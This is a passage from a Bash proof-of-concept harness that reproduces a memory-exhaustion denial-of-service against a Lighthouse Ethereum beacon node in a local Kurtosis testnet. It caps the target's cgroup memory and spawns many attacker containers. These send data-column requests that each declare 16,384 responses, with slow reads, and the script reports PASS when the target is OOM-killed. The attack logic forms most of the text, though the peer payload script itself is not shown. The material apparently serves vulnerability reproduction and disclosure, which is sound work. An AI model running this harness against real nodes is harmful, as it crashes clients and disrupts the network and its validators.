  docker logs "$TARGET_CONTAINER_ID" > "$OUT_DIR/logs/target-before-restart.log" 2>&1
  extract_custody_columns "$OUT_DIR/logs/target-before-restart.log" > "$OUT_DIR/fixture/advertised-columns.txt"
  if [[ ! -s "$OUT_DIR/fixture/advertised-columns.txt" ]]; then
    echo "[error] target advertised no data-column custody topics" >&2
    return 5
  fi
  local pre_restart_column
  pre_restart_column=""
  for ((attempt = 1; attempt <= 60; attempt++)); do
    pre_restart_column="$(find_available_column "$TARGET_HTTP_PORT" "$OUT_DIR/fixture/advertised-columns.txt" before-restart || true)"
    [[ -n "$pre_restart_column" ]] && break
    sleep 1
  done
  if [[ -z "$pre_restart_column" ]]; then
    echo "[error] target did not import any advertised custody column for the fixture" >&2
    return 5
  fi
  printf '%s\n' "$pre_restart_column" > "$OUT_DIR/fixture/pre-restart-column.txt"

  echo "[info] restarting only the ordinary target to select the persisted DB path"
  docker restart "$TARGET_CONTAINER_ID" > "$OUT_DIR/target-restart.txt"
  cp "$OUT_DIR/services/${TARGET_SERVICE}-initial.json" "$OUT_DIR/services/${TARGET_SERVICE}-restarted.json"
  TARGET_CONTAINER_ID="$(container_for_service "$TARGET_SERVICE")"
  wait_for_url "http://127.0.0.1:${TARGET_HTTP_PORT}/eth/v1/node/identity" "$OUT_DIR/snapshots/target-identity-restarted.json"
  wait_for_url "http://127.0.0.1:${TARGET_HTTP_PORT}/eth/v1/beacon/headers/${FIXTURE_ROOT}" "$OUT_DIR/fixture/target-header-after-restart.json"

  local selected_column
  selected_column="$(find_available_column "$TARGET_HTTP_PORT" "$OUT_DIR/fixture/advertised-columns.txt" after-restart || true)"
  if [[ -z "$selected_column" ]]; then
    echo "[error] no advertised fixture column survived the target restart" >&2
    return 5
  fi
  printf '%s\n' "$selected_column" > "$OUT_DIR/fixture/selected-column.txt"
  echo "[info] persisted custody column verified: column=$selected_column"

  TARGET_CGROUP_DIR=/sys/fs/cgroup/vec012-target
  sudo cat "$TARGET_CGROUP_DIR/memory.max" > "$OUT_DIR/shared-memory-max.txt"
  sudo cat "$TARGET_CGROUP_DIR/memory.swap.max" > "$OUT_DIR/shared-swap-max.txt"
  docker inspect "$TARGET_CONTAINER_ID" > "$OUT_DIR/target-memory-limit.json"
  local applied_memory applied_swap
  applied_memory="$(cat "$OUT_DIR/shared-memory-max.txt")"
  applied_swap="$(cat "$OUT_DIR/shared-swap-max.txt")"
  if [[ "$applied_memory" != "$target_memory_bytes" || "$applied_swap" != "0" ]]; then
    echo "[error] shared EL+CL memory/no-swap limit did not read back exactly" >&2
    return 6
  fi
  echo "[info] shared EL+CL cgroup verified: memory=$applied_memory swap=$applied_swap"
  local target_pid
  target_pid="$(docker inspect --format '{{.State.Pid}}' "$TARGET_CONTAINER_ID")"
  local target_cgroup_path
  target_cgroup_path="$(cut -d: -f3 "/proc/${target_pid}/cgroup")"
  if [[ ! "$target_pid" =~ ^[1-9][0-9]*$ ]] || [[ "$target_cgroup_path" != /vec012-target/* ]] || ! sudo test -r "$TARGET_CGROUP_DIR/memory.current" || ! sudo test -r "$TARGET_CGROUP_DIR/memory.peak"; then
    echo "[error] target cgroup v2 current/peak counters are unavailable" >&2
    return 6
  fi
  sudo cat "/sys/fs/cgroup${target_cgroup_path}/memory.max" > "$OUT_DIR/cl-memory-max.txt"
  if (( cl_memory_limit_bytes > 0 )) && [[ "$(cat "$OUT_DIR/cl-memory-max.txt")" != "$cl_memory_limit_bytes" ]]; then
    echo "[error] Lighthouse-only cgroup cap did not read back exactly" >&2
    return 6
  fi
  local target_el_container_id target_el_pid target_el_cgroup_path
  target_el_container_id="$(container_for_service el-2-geth-lighthouse)"
  target_el_pid="$(docker inspect --format '{{.State.Pid}}' "$target_el_container_id")"
  target_el_cgroup_path="$(cut -d: -f3 "/proc/${target_el_pid}/cgroup")"
  if [[ "$target_el_cgroup_path" != /vec012-target/* ]]; then
    echo "[error] target EL is outside the shared cgroup: $target_el_cgroup_path" >&2
    return 6
  fi
  printf '%s\n%s\n' "$target_cgroup_path" "$target_el_cgroup_path" > "$OUT_DIR/shared-target-members.txt"
  sudo cat "$TARGET_CGROUP_DIR/memory.events" > "$OUT_DIR/shared-memory-events-before.txt"

  docker logs "$TARGET_CONTAINER_ID" > "$OUT_DIR/logs/target-restarted.log" 2>&1
  local topic peer_id head_root head_slot finalized_root finalized_epoch target_multiaddr
  local target_network target_internal_ip network_endpoint
  topic="$(extract_beacon_topic "$OUT_DIR/logs/target-restarted.log")"
  peer_id="$(jq -r '.data.peer_id // empty' "$OUT_DIR/snapshots/target-identity-restarted.json")"
  curl -fsS "http://127.0.0.1:${TARGET_HTTP_PORT}/eth/v1/beacon/headers/head" > "$OUT_DIR/snapshots/target-before-attack.json"
  curl -fsS "http://127.0.0.1:${CONTROL_HTTP_PORT}/eth/v1/beacon/headers/head" > "$OUT_DIR/snapshots/control-before-attack.json"
  curl -fsS "http://127.0.0.1:${TARGET_HTTP_PORT}/eth/v1/beacon/states/head/finality_checkpoints" > "$OUT_DIR/snapshots/target-finality-before-attack.json"
  curl -fsS "http://127.0.0.1:${TARGET_METRICS_PORT}/metrics" > "$OUT_DIR/metrics-before.prom"
  head_root="$(jq -r '.data.root // empty' "$OUT_DIR/snapshots/target-before-attack.json")"
  head_slot="$(jq -r '.data.header.message.slot // empty' "$OUT_DIR/snapshots/target-before-attack.json")"
  finalized_root="$(jq -r '.data.finalized.root // empty' "$OUT_DIR/snapshots/target-finality-before-attack.json")"
  finalized_epoch="$(jq -r '.data.finalized.epoch // empty' "$OUT_DIR/snapshots/target-finality-before-attack.json")"
  network_endpoint="$(container_network_endpoint "$OUT_DIR/target-memory-limit.json")"
  read -r target_network target_internal_ip <<< "$network_endpoint"
  target_multiaddr="/ip4/${target_internal_ip}/tcp/${TARGET_P2P_PRIVATE_PORT}/p2p/${peer_id}"
  if [[ ! "$topic" =~ ^/eth2/[0-9a-fA-F]{8}/beacon_block/ssz_snappy$ || ! "$head_root" =~ ^0x[0-9a-fA-F]{64}$ || ! "$finalized_root" =~ ^0x[0-9a-fA-F]{64}$ || ! "$head_slot" =~ ^[0-9]+$ || ! "$finalized_epoch" =~ ^[0-9]+$ || -z "$target_network" || ! "$target_internal_ip" =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ || ! "$TARGET_P2P_PRIVATE_PORT" =~ ^[1-9][0-9]*$ ]]; then
    echo "[error] failed to derive target STATUS/P2P metadata" >&2
    return 6
  fi
  jq -n \
    --arg target "$target_multiaddr" --arg topic "$topic" --arg root "$FIXTURE_ROOT" \
    --argjson column "$selected_column" --argjson peers "$peer_count" \
    --arg profile "$request_profile" --argjson fixture_slot "$FIXTURE_SLOT" \
    '{target_backend:$target,transport:"unprivileged per-peer containers with loopback-only sender",topic:$topic,fixture_root:$root,fixture_slot:$fixture_slot,column:$column,peer_count:$peers,request_profile:$profile,identifiers:128,indices_per_identifier:128}' \
    > "$OUT_DIR/attack.json"

  docker stats --no-stream "$TARGET_CONTAINER_ID" "$CONTROL_CONTAINER_ID" > "$OUT_DIR/docker-stats-before.txt"
  sample_resources &
  SAMPLER_PID=$!
  local container_id
  echo "[info] creating $peer_count unprivileged attacker containers on the Kurtosis network"
  for ((peer = 1; peer <= peer_count; peer++)); do
    container_id="$(docker create \
      --network "$target_network" \
      --label "fef071.enclave=$ENCLAVE_NAME" \
      --label "fef071.peer=$peer" \
      --env "FEF071_SLOW_READ_INTERVAL_MS=$slow_read_interval_ms" \
      --env "FEF071_SLOW_READ_BYTES=$slow_read_bytes" \
      --env "FEF071_SECOND_PAIR_DELAY_MS=$second_pair_delay_ms" \
      --entrypoint sleep \
      "$ATTACKER_IMAGE" infinity)"
    if [[ ! "$container_id" =~ ^[0-9a-f]{64}$ ]]; then
      echo "[error] failed to create attacker container $peer" >&2
      return 7
    fi
    ATTACK_CONTAINER_IDS+=("$container_id")
    printf '%s\n' "$container_id" > "$OUT_DIR/attackers/peer-${peer}.container-id"
  done
  local start_pids=()
  for container_id in "${ATTACK_CONTAINER_IDS[@]}"; do
    docker start "$container_id" >/dev/null &
    start_pids+=("$!")
  done
  for pid in "${start_pids[@]}"; do
    wait "$pid"
  done
  local attacker_endpoint attacker_network attacker_ip distinct_source_ips
  : > "$OUT_DIR/attackers/source-ips.txt"
  for ((peer = 1; peer <= peer_count; peer++)); do
    container_id="${ATTACK_CONTAINER_IDS[$((peer - 1))]}"
    docker inspect "$container_id" > "$OUT_DIR/attackers/peer-${peer}.container-before-start.json"
    attacker_endpoint="$(container_network_endpoint "$OUT_DIR/attackers/peer-${peer}.container-before-start.json")"
    read -r attacker_network attacker_ip <<< "$attacker_endpoint"
    if [[ "$attacker_network" != "$target_network" || ! "$attacker_ip" =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
      echo "[error] attacker container $peer has no valid endpoint on the target network" >&2
      return 7
    fi
    printf '%s\n' "$attacker_ip" >> "$OUT_DIR/attackers/source-ips.txt"
  done
  distinct_source_ips="$(sort -u "$OUT_DIR/attackers/source-ips.txt" | wc -l | tr -d ' ')"
  if [[ "$distinct_source_ips" != "$peer_count" ]]; then
    echo "[error] expected $peer_count distinct attacker addresses, found $distinct_source_ips" >&2
    return 7
  fi
  jq --argjson distinct_source_ips "$distinct_source_ips" \
    '. + {distinct_source_ips:$distinct_source_ips}' \
    "$OUT_DIR/attack.json" > "$OUT_DIR/attack.json.tmp"
  mv "$OUT_DIR/attack.json.tmp" "$OUT_DIR/attack.json"
  echo "[info] verified $distinct_source_ips distinct attacker bridge addresses"
  sudo cat "$TARGET_CGROUP_DIR/memory.current" > "$OUT_DIR/cgroup-memory-baseline-bytes.txt"
  sudo cat "$TARGET_CGROUP_DIR/memory.peak" > "$OUT_DIR/cgroup-memory-peak-before-bytes.txt"
  sample_cgroup_memory
  echo "[info] launching $peer_count fresh peers with ${peer_start_spacing_ms} ms spacing; each request declares 16,384 responses"
  local attack_start
  attack_start="$(timestamp)"
  printf '%s\n' "$attack_start" > "$OUT_DIR/attack-start.txt"
  (
    for ((sample = 0; sample < 200; sample++)); do
      printf 'sample_time=%s\n' "$(date -u +%Y-%m-%dT%H:%M:%S.%3NZ)"
      curl -fsS --max-time 1 "http://127.0.0.1:${TARGET_METRICS_PORT}/metrics" 2>/dev/null |
        grep -E '^(inbound_limiter_(delayed|rejected)_requests|beacon_processor_(work_events_(rx|started|ignored)_count|worker_time_(count|sum)|workers_active_gauge_by_type)\{type="data_columns_by_(range|roots)_request")' || true
      sleep 0.2
    done
  ) > "$OUT_DIR/inbound-limiter-samples.txt" &
  local limiter_sampler_pid="$!"
  for ((peer = 1; peer <= peer_count; peer++)); do
    container_id="${ATTACK_CONTAINER_IDS[$((peer - 1))]}"
    if [[ "${TIMESTAMP_PEER_STDERR:-0}" == "1" ]]; then
      docker exec -e "FEF071_REQUEST_PROFILE=$request_profile" "$container_id" /opt/fef071/container-entrypoint.sh \
        "$target_internal_ip" "$TARGET_P2P_PRIVATE_PORT" "$peer_id" \
        "$topic" "$head_root" "$head_slot" "$finalized_root" "$finalized_epoch" \
        "$FIXTURE_ROOT" "$selected_column" "$FIXTURE_SLOT" "$hold_seconds" \
        > "$OUT_DIR/attackers/peer-${peer}.stdout" \
        2> >(python3 -u "$SCRIPT_DIR/timestamp_peer_stderr.py" > "$OUT_DIR/attackers/peer-${peer}.stderr") &
    else
      docker exec -e "FEF071_REQUEST_PROFILE=$request_profile" "$container_id" /opt/fef071/container-entrypoint.sh \
        "$target_internal_ip" "$TARGET_P2P_PRIVATE_PORT" "$peer_id" \
        "$topic" "$head_root" "$head_slot" "$finalized_root" "$finalized_epoch" \
        "$FIXTURE_ROOT" "$selected_column" "$FIXTURE_SLOT" "$hold_seconds" \
        > "$OUT_DIR/attackers/peer-${peer}.stdout" \
        2> "$OUT_DIR/attackers/peer-${peer}.stderr" &
    fi
    ATTACK_EXEC_PIDS+=("$!")
    if (( peer_start_spacing_ms > 0 && peer < peer_count )); then
      sleep "$(printf '%d.%03d' "$((peer_start_spacing_ms / 1000))" "$((peer_start_spacing_ms % 1000))")"
    fi
  done

  local oom_seen=false
  for ((attempt = 1; attempt <= watch_seconds; attempt++)); do
    docker inspect "$TARGET_CONTAINER_ID" > "$OUT_DIR/target-outcome-live.json"
    if [[ "$(jq -r '.[0].State.OOMKilled' "$OUT_DIR/target-outcome-live.json")" == "true" ]]; then
      oom_seen=true
      break
    fi
    if [[ "$(jq -r '.[0].State.Status' "$OUT_DIR/target-outcome-live.json")" == "exited" ]]; then
      break
    fi
    sleep 1
  done
  sleep 2
  kill "$limiter_sampler_pid" 2>/dev/null || true
  wait "$limiter_sampler_pid" 2>/dev/null || true
  touch "$OUT_DIR/stop-sampler"
  wait "$SAMPLER_PID" || true
  SAMPLER_PID=""
  touch "$OUT_DIR/stop-cgroup-sampler"
  wait "$CGROUP_SAMPLER_PID" || true
  CGROUP_SAMPLER_PID=""
  sudo cat "$TARGET_CGROUP_DIR/memory.current" > "$OUT_DIR/cgroup-memory-after-bytes.txt" 2> "$OUT_DIR/cgroup-memory-after.stderr" || true
  sudo cat "$TARGET_CGROUP_DIR/memory.peak" > "$OUT_DIR/cgroup-memory-peak-after-bytes.txt" 2> "$OUT_DIR/cgroup-memory-peak-after.stderr" || true
  sudo cat "$TARGET_CGROUP_DIR/memory.events" > "$OUT_DIR/shared-memory-events-after.txt" 2>/dev/null || true
  docker inspect "$target_el_container_id" > "$OUT_DIR/target-el-outcome.json" 2>&1 || true
  finalize_attack_containers

  docker inspect "$TARGET_CONTAINER_ID" > "$OUT_DIR/target-outcome.json"
  capture_url_exit "http://127.0.0.1:${TARGET_METRICS_PORT}/metrics" "$OUT_DIR/metrics-after.prom"
  capture_url_exit "http://127.0.0.1:${TARGET_HTTP_PORT}/eth/v1/beacon/headers/head" "$OUT_DIR/snapshots/target-after-attack.json"
  capture_url_exit "http://127.0.0.1:${CONTROL_HTTP_PORT}/eth/v1/beacon/headers/head" "$OUT_DIR/snapshots/control-after-attack.json"
  local target_curl_exit control_curl_exit verdict sent_count
  target_curl_exit="$(cat "$OUT_DIR/snapshots/target-after-attack.json.curl-exit")"
  control_curl_exit="$(cat "$OUT_DIR/snapshots/control-after-attack.json.curl-exit")"
  sent_count="$(grep -l 'request_sent=true' "$OUT_DIR/attackers/"*.stderr 2>/dev/null | wc -l | tr -d ' ')"
  verdict="$(oom_verdict "$OUT_DIR/target-outcome.json" "$target_curl_exit" "$control_curl_exit" "$sent_count")"
  local final_status final_exit final_oom final_memory final_swap
  final_status="$(jq -r '.[0].State.Status' "$OUT_DIR/target-outcome.json")"
  final_exit="$(jq -r '.[0].State.ExitCode' "$OUT_DIR/target-outcome.json")"
  final_oom="$(jq -r '.[0].State.OOMKilled' "$OUT_DIR/target-outcome.json")"
  final_memory="$(cat "$OUT_DIR/shared-memory-max.txt")"
  final_swap="$(cat "$OUT_DIR/shared-swap-max.txt")"
  jq -n \
    --arg verdict "$verdict" --arg status "$final_status" --argjson exit_code "$final_exit" \
    --argjson oom "$final_oom" --argjson memory "$final_memory" --argjson memory_swap "$final_swap" \
    --argjson target_curl_exit "$target_curl_exit" --argjson control_curl_exit "$control_curl_exit" \
    --argjson attempted "$peer_count" --argjson sent "$sent_count" --argjson oom_seen "$oom_seen" \
    '{verdict:$verdict,target:{status:$status,exit_code:$exit_code,oom_killed:$oom,memory:$memory,memory_swap:$memory_swap,http_curl_exit:$target_curl_exit},control:{http_curl_exit:$control_curl_exit},attackers:{attempted:$attempted,request_sent:$sent},oom_seen:$oom_seen}' \
    > "$OUT_DIR/summary.json"

  echo
  echo "================================================================"
  if [[ "$verdict" == "PASS" ]]; then
    echo "PASS: LIGHTHOUSE TARGET WAS OOM-KILLED"
  else
    echo "FAIL: EXACT OOM OUTCOME WAS NOT OBSERVED"
  fi
  echo "target:  status=$final_status exit=$final_exit OOMKilled=$final_oom"
  echo "cgroup:  memory=$final_memory memory-swap=$final_swap"
  echo "HTTP:    target_curl_exit=$target_curl_exit control_curl_exit=$control_curl_exit"
  echo "peers:   attempted=$peer_count request_sent=$sent_count"
  echo "evidence: $OUT_DIR"
  echo "================================================================"
  echo

  if [[ "$verdict" != "PASS" ]]; then
    return 1
  fi
  return 0
}

if [[ "${BASH_SOURCE[0]}" == "$0" ]]; then
  main "$@"
fi
